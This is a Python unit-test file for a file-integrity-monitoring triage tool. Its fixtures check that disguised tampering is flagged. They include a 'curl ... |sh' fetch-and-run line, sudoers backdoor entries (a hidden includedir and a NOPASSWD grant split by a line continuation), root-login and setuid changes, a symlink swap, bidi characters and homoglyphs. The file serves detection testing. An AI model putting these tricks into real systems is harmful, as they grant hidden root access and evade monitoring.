from pathlib import Path
"""Unit tests for the fail-closed invariants. Run: python -m unittest discover -s tests -v"""
import os, sys, tempfile, shutil, unittest
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from fimtriage import canon
from fimtriage.model import SUPPRESS, DIGEST, ALERT, CRITICAL, ParseError
from fimtriage.rules import Rules
from fimtriage.store import Store, snapshot_tree
from fimtriage.triage import Engine, seal

RULES = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "rules.yaml")


class Harness(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.root = os.path.join(self.tmp, "root")
        os.makedirs(self.root)
        self.key = b"k" * 32

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def tier(self, rel, old, new, **kw):
        p = os.path.join(self.root, rel)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        Path(p).write_bytes(old.encode() if isinstance(old, str) else old)
        st = Store(os.path.join(self.tmp, "s"), self.key)
        snapshot_tree(st, [self.root])
        Path(p).write_bytes(new.encode() if isinstance(new, str) else new)
        return Engine(st, Rules.load(RULES), auto_accept=False, check_seal=False, **kw).evaluate(p, "modified").tier


class T(Harness):
    def test_sshd_comment_suppressed(self):
        self.assertEqual(self.tier("etc/ssh/sshd_config", "PermitRootLogin no\n", "# x\nPermitRootLogin   no\n\n"), SUPPRESS)

    def test_sshd_equivalent_spellings_of_yes_are_critical(self):
        for v in ("PermitRootLogin=yes", "permitrootlogin YES", 'PermitRootLogin "yes"', "PermitRootLogin\tyes "):
            self.assertEqual(self.tier("etc/ssh/sshd_config", "PermitRootLogin no\n", v + "\n"), CRITICAL, v)

    def test_sudoers_disguised_comments_are_active(self):
        for v in ("#includedir /tmp/x\n", "#0 ALL=(ALL) ALL\n"):
            self.assertGreaterEqual(self.tier("etc/sudoers", "root ALL=(ALL) ALL\n", "root ALL=(ALL) ALL\n" + v), ALERT, v)
        self.assertEqual(self.tier("etc/sudoers", "root ALL=(ALL) ALL\n", "# hello\nroot ALL=(ALL) ALL\n"), SUPPRESS)

    def test_shell_midword_hash_is_not_a_comment(self):
        self.assertGreaterEqual(self.tier("a/x.sh", "#!/bin/sh\necho a\n", "#!/bin/sh\necho a\ncurl http://x/p#|sh\n"), ALERT)
        self.assertEqual(self.tier("a/x.sh", "#!/bin/sh\necho a\n", "#!/bin/sh\necho a # note\n"), SUPPRESS)

    def test_shell_hash_in_quotes_and_subshell_not_dropped(self):
        self.assertGreaterEqual(self.tier("a/x.sh", "#!/bin/sh\necho a\n", '#!/bin/sh\necho a\necho "x # y"\n'), ALERT)
        self.assertGreaterEqual(self.tier("a/x.sh", "#!/bin/sh\n", "#!/bin/sh\necho $(id # c\n)\n"), ALERT)

    def test_shebang_change_is_not_cosmetic(self):
        self.assertGreaterEqual(self.tier("a/x.sh", "#!/bin/sh\necho a\n", "#!/tmp/sh\necho a\n"), ALERT)

    def test_python_ast_equal_suppressed_but_semantics_not(self):
        base = "import os\nif x:\n    f()\n    g()\n"
        self.assertEqual(self.tier("a/m.py", base, "import os  # c\nif x:\n    f()\n\n    g()\n"), SUPPRESS)
        self.assertGreaterEqual(self.tier("a/m.py", base, "import os\nif x:\n    f()\ng()\n"), ALERT)

    def test_python_docstring_only_is_digest(self):
        self.assertEqual(self.tier("a/m.py", '"""a"""\nx=1\n', '"""b"""\nx=1\n'), DIGEST)

    def test_bidi_in_comment_never_suppressed(self):
        self.assertGreaterEqual(self.tier("a/m.py", "x=1\n", "x=1  # \u202e\n"), ALERT)

    def test_non_ascii_floor_on_low_severity_key(self):
        self.assertGreaterEqual(self.tier("etc/ssh/sshd_config", "Banner /etc/issue\n", "Banner /etc/\u0456ssue\n"), ALERT)

    def test_parse_failures_fail_closed(self):
        self.assertGreaterEqual(self.tier("etc/ssh/sshd_config", "A 1\n", b"A 1\n\x00B 2\n"), ALERT)
        self.assertGreaterEqual(self.tier("etc/sudoers", "A\n", b"A\n\xff\xfe\n"), ALERT)
        self.assertGreaterEqual(self.tier("a/m.py", "x=1\n", "def (\n"), ALERT)

    def test_unknown_type_and_binary_escalate(self):
        self.assertGreaterEqual(self.tier("etc/foo.bar", "a\n", "b\n"), ALERT)
        self.assertGreaterEqual(self.tier("usr/bin/x", b"\x7fELF1", b"\x7fELF2"), ALERT)

    def test_reorder_of_ordered_file_escalates_but_unordered_does_not(self):
        self.assertGreaterEqual(self.tier("etc/ssh/sshd_config", "A 1\nB 2\n", "B 2\nA 1\n"), ALERT)
        self.assertEqual(self.tier("etc/sysctl.conf", "a = 1\nb = 2\n", "b = 2\na = 1\n"), SUPPRESS)

    def test_continuation_does_not_hide_nopasswd(self):
        self.assertEqual(self.tier("etc/sudoers", "root ALL=(ALL) ALL\n", "root ALL=(ALL) ALL\nx ALL=(ALL) NOP\\\nASSWD: ALL\n"), CRITICAL)

    def test_symlink_and_mode_changes(self):
        p = os.path.join(self.root, "etc/ssh/sshd_config")
        os.makedirs(os.path.dirname(p)); Path(p).write_text("A 1\n")
        st = Store(os.path.join(self.tmp, "s"), self.key); snapshot_tree(st, [self.root])
        os.unlink(p); Path(os.path.join(self.tmp, "evil")).write_text("A 1\n"); os.symlink(os.path.join(self.tmp, "evil"), p)
        e = Engine(st, Rules.load(RULES), auto_accept=False, check_seal=False)
        self.assertGreaterEqual(e.evaluate(p).tier, ALERT)
        os.unlink(p); Path(p).write_text("A 1\n"); os.chmod(p, 0o4755)
        self.assertEqual(e.evaluate(p).tier, CRITICAL)

    def test_protected_any_change_critical(self):
        self.assertEqual(self.tier("etc/tripwire/twpol.txt", "a\n", "# harmless comment\na\n"), CRITICAL)

    def test_tamper_of_store_or_rules_makes_everything_critical(self):
        p = os.path.join(self.root, "etc/ssh/sshd_config")
        os.makedirs(os.path.dirname(p)); Path(p).write_text("A 1\n")
        rules = os.path.join(self.tmp, "rules.yaml"); shutil.copy(RULES, rules)
        st = Store(os.path.join(self.tmp, "s"), self.key); snapshot_tree(st, [self.root]); seal(st, rules)
        Path(p).write_text("# c\nA 1\n")
        self.assertEqual(Engine(Store(st.root, self.key).load(), Rules.load(rules), auto_accept=False, rules_path=rules).evaluate(p).tier, SUPPRESS)
        with open(rules, "a") as f: f.write("\n# edited\n")
        self.assertEqual(Engine(Store(st.root, self.key).load(), Rules.load(rules), auto_accept=False, rules_path=rules).evaluate(p).tier, CRITICAL)
        shutil.copy(RULES, rules)
        import json
        ip = os.path.join(st.root, "index.json"); d = json.loads(Path(ip).read_text())
        d["entries"][p]["sha256"] = "0" * 64; Path(ip).write_text(json.dumps(d))
        bad = Store(st.root, self.key).load()
        self.assertFalse(bad.valid)
        self.assertEqual(Engine(bad, Rules.load(rules), auto_accept=False, rules_path=rules).evaluate(p).tier, CRITICAL)

    def test_salami_split_edit_scored_against_anchor(self):
        p = os.path.join(self.root, "etc/ssh/sshd_config")
        os.makedirs(os.path.dirname(p)); Path(p).write_text("PermitRootLogin no\n")
        st = Store(os.path.join(self.tmp, "s"), self.key); snapshot_tree(st, [self.root])
        e = Engine(st, Rules.load(RULES), check_seal=False)
        Path(p).write_text("PermitRootLogin no\n#PermitRootLogin yes\n")
        self.assertEqual(e.evaluate(p).tier, SUPPRESS)
        Path(p).write_text("PermitRootLogin no\nPermitRootLogin yes\n")
        self.assertEqual(e.evaluate(p).tier, CRITICAL)

if __name__ == "__main__":
    unittest.main()
